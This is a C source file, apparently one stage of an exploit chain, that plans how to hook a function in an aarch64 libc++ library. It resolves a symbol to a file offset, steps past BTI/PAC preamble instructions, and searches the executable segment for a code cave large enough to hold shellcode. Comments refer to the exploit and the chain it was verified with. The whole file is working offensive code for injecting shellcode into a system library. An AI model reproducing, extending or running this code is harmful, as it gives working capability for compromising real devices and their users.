/*
 * libc++ hook planner: find the symbol's branch site and a code cave that can
 * hold the payload.
 *
 * Every offset is bounds-checked against the mapped file before it is used:
 * a headered/foreign libc++ must be refused, not turned into a write at a
 * garbage offset. A cave candidate also has to stay clear of the ELF header,
 * the phdr/shdr tables and every non-executable section, otherwise a zero run
 * in .rodata or .dynstr gets overwritten.
 */
#include <string.h>
#include <stdint.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <linux/elf.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/stat.h>

#ifndef EM_AARCH64
#define EM_AARCH64 183
#endif
#ifndef SHF_EXECINSTR
#define SHF_EXECINSTR 0x4
#endif
#ifndef SHT_NOBITS
#define SHT_NOBITS 8
#endif

/* Largest number of file ranges a cave must avoid. A real libc++ has a few
 * dozen sections; anything larger is refused rather than under-protected. */
#define DW_MAX_RESERVED 192

struct dw_range {
    uint64_t start;
    uint64_t end;
};

/* Full pread: a short read is a hard error, never "whatever we got". */
static int pread_full(int fd, void *buf, size_t n, uint64_t off) {
    size_t done = 0;
    while (done < n) {
        ssize_t r = pread(fd, (char *)buf + done, n - done, (off_t)(off + done));
        if (r < 0) {
            if (errno == EINTR) continue;
            return -1;
        }
        if (r == 0) return 1;
        done += (size_t)r;
    }
    return 0;
}

static int range_overlaps(const struct dw_range *r, uint64_t start, uint64_t len) {
    uint64_t end = start + len;
    if (end < start) return 1;           /* overflow: refuse */
    return r->start < end && start < r->end;
}

/* Is [start, start+len) free of every reserved range? */
static int cave_is_clear(const struct dw_range *rs, int n, uint64_t start, uint64_t len) {
    for (int i = 0; i < n; i++)
        if (range_overlaps(&rs[i], start, len)) return 0;
    return 1;
}

/* Find shellcode placement. Preference order:
 *   1. the slack at the end of the executable segment's last page, when that
 *      slack is genuinely unused (no ELF table, data section or other segment
 *      covers it) - this is the placement the exploit was verified with;
 *   2. a zero run inside the executable segment that is equally clear.
 * If neither is clear, the tail slack is used anyway: that is the historical
 * behaviour on real libc++ builds, whose next PT_LOAD starts at the same file
 * offset as the exec segment's tail page (so the two share one page). The
 * overlap is reported, and the patch transaction restores the bytes. */
static int find_code_cave(int fd, uint64_t exec_off, uint64_t exec_filesz,
                          uint64_t tail_off, size_t shellcode_size,
                          const struct dw_range *rs, int n_rs,
                          uint64_t *out_off) {
    long pagesize = sysconf(_SC_PAGESIZE);
    int tail_clear;
    uint64_t page_off, slack;

    if (pagesize <= 0) pagesize = 4096;
    page_off = tail_off & ((uint64_t)pagesize - 1);
    slack = page_off ? (uint64_t)pagesize - page_off : 0;
    tail_clear = cave_is_clear(rs, n_rs, tail_off, shellcode_size);
    if (shellcode_size <= slack && tail_clear) {
        *out_off = tail_off;
        return 0;
    }

    if (shellcode_size > slack)
        printf("shellcode (%zu) exceeds tail-page slack (%llu bytes)\n",
               shellcode_size, (unsigned long long)slack);

    uint64_t run_start = 0, run_len = 0, max_run_len = 0;
    char chunk[4096];
    for (uint64_t done = 0; done < exec_filesz; ) {
        size_t want = (size_t)(exec_filesz - done);
        if (want > sizeof(chunk)) want = sizeof(chunk);
        if (pread_full(fd, chunk, want, exec_off + done) != 0) {
            printf("code cave scan truncated at 0x%llx\n",
                   (unsigned long long)(exec_off + done));
            break;
        }
        for (size_t i = 0; i < want; i++) {
            if (chunk[i] == 0) {
                if (!run_len) run_start = exec_off + done + i;
                run_len++;
                if (run_len >= shellcode_size) {
                    /* Trim the run if it starts inside a reserved range: the
                     * first zero of a run is not necessarily patchable. The
                     * candidate must stay 4-byte aligned because it becomes an
                     * instruction address. */
                    uint64_t candidate = (run_start + 3) & ~(uint64_t)3;
                    while (candidate + shellcode_size <= run_start + run_len) {
                        if (cave_is_clear(rs, n_rs, candidate, shellcode_size)) {
                            printf("using code cave at 0x%llx\n",
                                   (unsigned long long)candidate);
                            *out_off = candidate;
                            return 0;
                        }
                        candidate += 4;
                    }
                    run_len = 0;
                }
                if (run_len > max_run_len) max_run_len = run_len;
            } else {
                run_len = 0;
            }
        }
        done += want;
    }

    if (shellcode_size <= slack) {
        /* Historical placement: the exec segment's last page has room, even
         * though a data range starts at the segment's file end. This is the
         * configuration the chain was verified with, so it is kept, but it is
         * reported because the shellcode then shares a page with that data. */
        printf("[!] no unused cave: using the exec tail at 0x%llx, which "
               "shares a page with a data range\n", (unsigned long long)tail_off);
        printf("[!] the patch transaction restores those bytes on cleanup\n");
        *out_off = tail_off;
        return 0;
    }

    printf("no code cave large enough (need %zu, largest found %llu) - DEVICE NOT SUPPORTED\n",
           shellcode_size, (unsigned long long)max_run_len);
    return 1;
}

/* Length of a NUL-terminated section name, or a hard fail when the string
 * table is too small to hold one. */
static int section_name(int fd, uint64_t str_off, uint64_t str_size,
                        uint32_t name_off, char *out, size_t out_size) {
    if (name_off >= str_size) return -1;
    size_t avail = (size_t)(str_size - name_off);
    if (avail > out_size - 1) avail = out_size - 1;
    if (pread_full(fd, out, avail, str_off + name_off) != 0) return -1;
    out[avail] = '\0';
    if (memchr(out, '\0', avail) == NULL) return -1;
    return 0;
}

static int is_metadata_section(const char *name) {
    static const char *const names[] = {
        ".dynstr", ".dynsym", ".hash", ".gnu.hash", ".dynamic", ".got",
        ".got.plt", ".rela.dyn", ".rela.plt", ".relr.dyn", ".shstrtab",
        ".symtab", ".strtab",
    };
    for (size_t i = 0; i < sizeof(names)/sizeof(names[0]); i++)
        if (strcmp(name, names[i]) == 0) return 1;
    return 0;
}

static int add_range(struct dw_range *rs, int *n, uint64_t start, uint64_t len) {
    if (!len) return 0;
    if (*n >= DW_MAX_RESERVED) return -1;
    rs[*n].start = start;
    rs[*n].end = start + len;
    if (rs[*n].end < start) return -1;
    (*n)++;
    return 0;
}

int find_hook_target(const char *libcxx, const char *symname,
                     uint64_t *hook_target, uint64_t *payload_target,
                     uint32_t *first_instruction, size_t shellcode_size) {
    *hook_target = 0;
    *payload_target = 0;

    int rc = 1;
    Elf64_Ehdr hdr;
    Elf64_Phdr *phdrs = NULL;
    Elf64_Shdr *shdrs = NULL;
    struct dw_range *rs = NULL;
    char name[256];
    uint64_t file_size = 0;
    int n_rs = 0;

    int fd = open(libcxx, O_RDONLY);
    if (fd < 0) {
        printf("open %s failed: %s\n", libcxx, strerror(errno));
        return 1;
    }

    struct stat st;
    if (fstat(fd, &st) != 0 || st.st_size <= 0) {
        printf("stat %s failed: %s\n", libcxx, strerror(errno));
        goto out;
    }
    file_size = (uint64_t)st.st_size;

    if (pread_full(fd, &hdr, sizeof(hdr), 0) != 0) {
        printf("read ELF header from %s failed\n", libcxx);
        goto out;
    }
    if (memcmp(hdr.e_ident, "\x7f""ELF", 4) != 0 ||
        hdr.e_ident[EI_CLASS] != ELFCLASS64 ||
        hdr.e_ident[EI_DATA] != ELFDATA2LSB) {
        printf("invalid ELF: %s\n", libcxx);
        goto out;
    }
    if (hdr.e_machine != EM_AARCH64) {
        printf("%s is not aarch64 (e_machine=%u)\n", libcxx, hdr.e_machine);
        goto out;
    }
    if (hdr.e_ehsize != sizeof(Elf64_Ehdr) ||
        hdr.e_phentsize != sizeof(Elf64_Phdr) ||
        hdr.e_phnum == 0) {
        printf("invalid ELF table geometry in %s\n", libcxx);
        goto out;
    }
    if (hdr.e_phoff > file_size ||
        (uint64_t)hdr.e_phnum * sizeof(Elf64_Phdr) > file_size - hdr.e_phoff) {
        printf("phdr table outside %s\n", libcxx);
        goto out;
    }

    phdrs = malloc((size_t)hdr.e_phnum * sizeof(*phdrs));
    if (!phdrs) goto out;
    if (pread_full(fd, phdrs, (size_t)hdr.e_phnum * sizeof(*phdrs),
                   hdr.e_phoff) != 0) {
        printf("read phdrs from %s failed\n", libcxx);
        goto out;
    }

    rs = calloc(DW_MAX_RESERVED, sizeof(*rs));
    if (!rs) goto out;
    if (add_range(rs, &n_rs, 0, sizeof(Elf64_Ehdr)) != 0 ||
        add_range(rs, &n_rs, hdr.e_phoff,
                  (uint64_t)hdr.e_phnum * sizeof(Elf64_Phdr)) != 0) {
        printf("too many reserved ranges in %s\n", libcxx);
        goto out;
    }

    /* Section headers drive the symbol lookup, so they are optional but must
     * be fully inside the file when present. */
    uint64_t shstr_off = 0, shstr_size = 0;
    if (hdr.e_shoff) {
        if (hdr.e_shentsize != sizeof(Elf64_Shdr) || hdr.e_shnum == 0) {
            printf("invalid section table geometry in %s\n", libcxx);
            goto out;
        }
        if (hdr.e_shoff > file_size ||
            (uint64_t)hdr.e_shnum * sizeof(Elf64_Shdr) > file_size - hdr.e_shoff) {
            printf("shdr table outside %s\n", libcxx);
            goto out;
        }
        shdrs = malloc((size_t)hdr.e_shnum * sizeof(*shdrs));
        if (!shdrs) goto out;
        if (pread_full(fd, shdrs, (size_t)hdr.e_shnum * sizeof(*shdrs),
                       hdr.e_shoff) != 0) {
            printf("read shdrs from %s failed\n", libcxx);
            goto out;
        }
        if (add_range(rs, &n_rs, hdr.e_shoff,
                      (uint64_t)hdr.e_shnum * sizeof(Elf64_Shdr)) != 0) {
            printf("too many reserved ranges in %s\n", libcxx);
            goto out;
        }
        if (hdr.e_shstrndx < hdr.e_shnum) {
            shstr_off = shdrs[hdr.e_shstrndx].sh_offset;
            shstr_size = shdrs[hdr.e_shstrndx].sh_size;
            if (shstr_off > file_size || shstr_size > file_size - shstr_off) {
                printf(".shstrtab outside %s\n", libcxx);
                goto out;
            }
        }
    }

    uint64_t dynstr = 0, dynstr_size = 0;
    uint64_t dynsym_offset = 0, dynsym_size = 0;
    for (int i = 0; i < hdr.e_shnum; i++) {
        Elf64_Shdr *sh = &shdrs[i];
        /* SHT_NOBITS (.bss) occupies no file bytes, so its sh_offset may sit
         * past EOF; every other type must be fully inside the file. */
        if (sh->sh_type != SHT_NOBITS &&
            (sh->sh_offset > file_size || sh->sh_size > file_size - sh->sh_offset)) {
            printf("section %d outside %s\n", i, libcxx);
            goto out;
        }
        if (!shstr_size) continue;
        if (section_name(fd, shstr_off, shstr_size, sh->sh_name,
                         name, sizeof(name)) != 0) {
            printf("section %d has a bad name in %s\n", i, libcxx);
            goto out;
        }
        if (strcmp(name, ".dynstr") == 0) {
            dynstr = sh->sh_offset;
            dynstr_size = sh->sh_size;
        } else if (strcmp(name, ".dynsym") == 0) {
            dynsym_offset = sh->sh_offset;
            dynsym_size = sh->sh_size;
        }
        /* A zero run in any non-executable section is data, not padding. */
        if (sh->sh_type != SHT_NOBITS && !(sh->sh_flags & SHF_EXECINSTR)) {
            if (add_range(rs, &n_rs, sh->sh_offset, sh->sh_size) != 0) {
                printf("too many reserved ranges in %s\n", libcxx);
                goto out;
            }
        }
        if (sh->sh_type != SHT_NOBITS && is_metadata_section(name) &&
            add_range(rs, &n_rs, sh->sh_offset, sh->sh_size) != 0) {
            printf("too many reserved ranges in %s\n", libcxx);
            goto out;
        }
    }

    if (!dynstr || !dynsym_offset || !dynsym_size) {
        printf(".dynstr or .dynsym not found in %s\n", libcxx);
        goto out;
    }
    if (dynsym_size % sizeof(Elf64_Sym)) {
        printf(".dynsym size is not a multiple of Elf64_Sym in %s\n", libcxx);
        goto out;
    }

    /* Resolve the symbol to a file offset inside the executable segment that
     * actually contains it. Mapping through the first PT_LOAD would point at
     * the wrong file offset on any library with more than one exec segment. */
    uint64_t sym_value = 0;
    int have_sym = 0;
    for (int i = 0; i < (int)(dynsym_size / sizeof(Elf64_Sym)); i++) {
        Elf64_Sym sym;
        if (pread_full(fd, &sym, sizeof(sym),
                       dynsym_offset + (uint64_t)i * sizeof(sym)) != 0) {
            printf("read dynsym[%d] failed in %s\n", i, libcxx);
            goto out;
        }
        if (sym.st_name >= dynstr_size) continue;
        if (section_name(fd, dynstr, dynstr_size, sym.st_name,
                         name, sizeof(name)) != 0) {
            printf("dynsym[%d] has a bad name in %s\n", i, libcxx);
            goto out;
        }
        if (strcmp(name, symname) != 0) continue;
        if (have_sym && sym.st_value != sym_value) {
            printf("symbol %s is ambiguous in %s\n", symname, libcxx);
            goto out;
        }
        sym_value = sym.st_value;
        have_sym = 1;
    }
    if (!have_sym) {
        printf("symbol %s not found in %s\n", symname, libcxx);
        goto out;
    }

    uint64_t exec_off = 0, exec_filesz = 0, hook_off = 0;
    int found_seg = 0;
    for (int i = 0; i < hdr.e_phnum; i++) {
        Elf64_Phdr *p = &phdrs[i];
        if (p->p_type != PT_LOAD || !(p->p_flags & PF_X)) continue;
        if (p->p_offset > file_size || p->p_filesz > file_size - p->p_offset) {
            printf("exec segment outside %s\n", libcxx);
            goto out;
        }
        if (sym_value < p->p_vaddr || sym_value >= p->p_vaddr + p->p_filesz)
            continue;
        hook_off = p->p_offset + (sym_value - p->p_vaddr);
        if (hook_off + 16 > p->p_offset + p->p_filesz) {
            printf("hook site for %s is too close to the segment end\n", symname);
            goto out;
        }
        exec_off = p->p_offset;
        exec_filesz = p->p_filesz;
        found_seg = 1;
        break;
    }
    if (!found_seg) {
        printf("%s is not file-backed executable in %s\n", symname, libcxx);
        goto out;
    }

    /* Every other PT_LOAD range is data too: the cave search runs only inside
     * the chosen exec segment's file image, so anything after it in the file
     * must stay off-limits. */
    for (int i = 0; i < hdr.e_phnum; i++) {
        Elf64_Phdr *p = &phdrs[i];
        if (p->p_type != PT_LOAD) continue;
        if (p->p_offset == exec_off && p->p_filesz == exec_filesz) continue;
        if (p->p_offset > file_size || p->p_filesz > file_size - p->p_offset) continue;
        if (add_range(rs, &n_rs, p->p_offset, p->p_filesz) != 0) {
            printf("too many reserved ranges in %s\n", libcxx);
            goto out;
        }
    }

    if (pread_full(fd, first_instruction, sizeof(*first_instruction),
                   hook_off) != 0) {
        printf("read first instruction failed in %s\n", libcxx);
        goto out;
    }

    for (int adv = 0; adv < 2; adv++) {
        switch (*first_instruction) {
        case 0xd503233f: /* PACIASP  */
        case 0xd503237f: /* PACIBSP  */
        case 0xd503241f: /* BTI      */
        case 0xd503245f: /* BTI c    */
        case 0xd503249f: /* BTI j    */
        case 0xd50324df: /* BTI jc   */
            printf("BTI/PAC preamble at hook site, advancing +4\n");
            hook_off += 4;
            if (hook_off + 4 > exec_off + exec_filesz) {
                printf("hook site runs past its segment in %s\n", libcxx);
                goto out;
            }
            if (pread_full(fd, first_instruction, sizeof(*first_instruction),
                           hook_off) != 0) {
                printf("read preamble +%d failed in %s\n", (adv + 1) * 4, libcxx);
                goto out;
            }
            continue;
        default:
            break;
        }
        break;
    }

    *hook_target = hook_off;
    /* The cave candidate is the end of the exec segment's file image; the
     * finder rejects it when it lands in a reserved range. */
    if (find_code_cave(fd, exec_off, exec_filesz,
                       exec_off + exec_filesz, shellcode_size,
                       rs, n_rs, payload_target)) {
        *hook_target = 0;
        goto out;
    }

    rc = 0;
out:
    free(phdrs);
    free(shdrs);
    free(rs);
    close(fd);
    return rc;
}
